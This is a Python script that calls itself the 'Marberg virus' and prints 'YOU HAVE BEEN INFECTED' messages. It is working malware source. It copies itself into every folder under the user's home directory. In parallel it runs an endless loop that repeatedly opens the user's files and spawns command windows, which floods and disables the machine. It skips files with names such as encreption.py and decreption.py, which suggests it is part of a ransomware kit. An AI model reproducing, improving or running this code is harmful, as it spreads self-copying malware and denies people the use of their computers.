import os
import subprocess
import platform
import sys
import shutil
import threading
import time

files=[]


f = "YOU HAVE BEEN INFECTED BY MARBERG VIRUS!!!"
if getattr(sys, 'frozen',False):
        BASE_DIR = os.path.dirname(sys.executable)
else:
        BASE_DIR = os.path.dirname(os.path.abspath(__file__))

os.makedirs(BASE_DIR, exist_ok=True)

with open(os.path.join(BASE_DIR,"file.txt"), "w", encoding="utf-8") as thefile:
        thefile.write(f)
        
        
for  file in os.listdir():
	if file == "encreption.py" or file == "icon.ico" or file == "hi.txt" or file == "MarbergV01.py" or file=="decreption.py":
		continue
	if os.path.isfile(file):
		files.append(file)


system = platform.system()

source_file = os.path.abspath(__file__)

homedir = os.getenv("USERPROFILE")

def copy():
    for root, dirs, files in os.walk(homedir):
        for d in dirs:
            dest_dir = os.path.join(root, d)
            dest_path = os.path.join(dest_dir, os.path.basename(source_file))

            try:
                if not os.path.exists(dest_path):
                    shutil.copy2(source_file, dest_dir)
            except PermissionError:
                continue
            except Exception as e:
                print(f"Error copying to {dest_dir}: {e}")


def inter():
       while True:
               for j in range(100):
                       for file in files:
                                for i in range(8):
                                        if system == "Windows":
                                                try:
                                                        os.startfile(file)
                                                        os.system(f'start cmd /k "color {i} & tree & tree"')
                                                except Exception as e:
                                                        print("failed")
                                        elif system == "Darwin":
                                                subprocess.run(["open", file])
                                        else:
                                                subprocess.run(["xdg-open", file])

task1=threading.Thread(target=copy)
task2=threading.Thread(target=inter)

task1.start()
task2.start()

task1.join()
task2.join()

print ("YOU HAVE BEEN INFECTED")


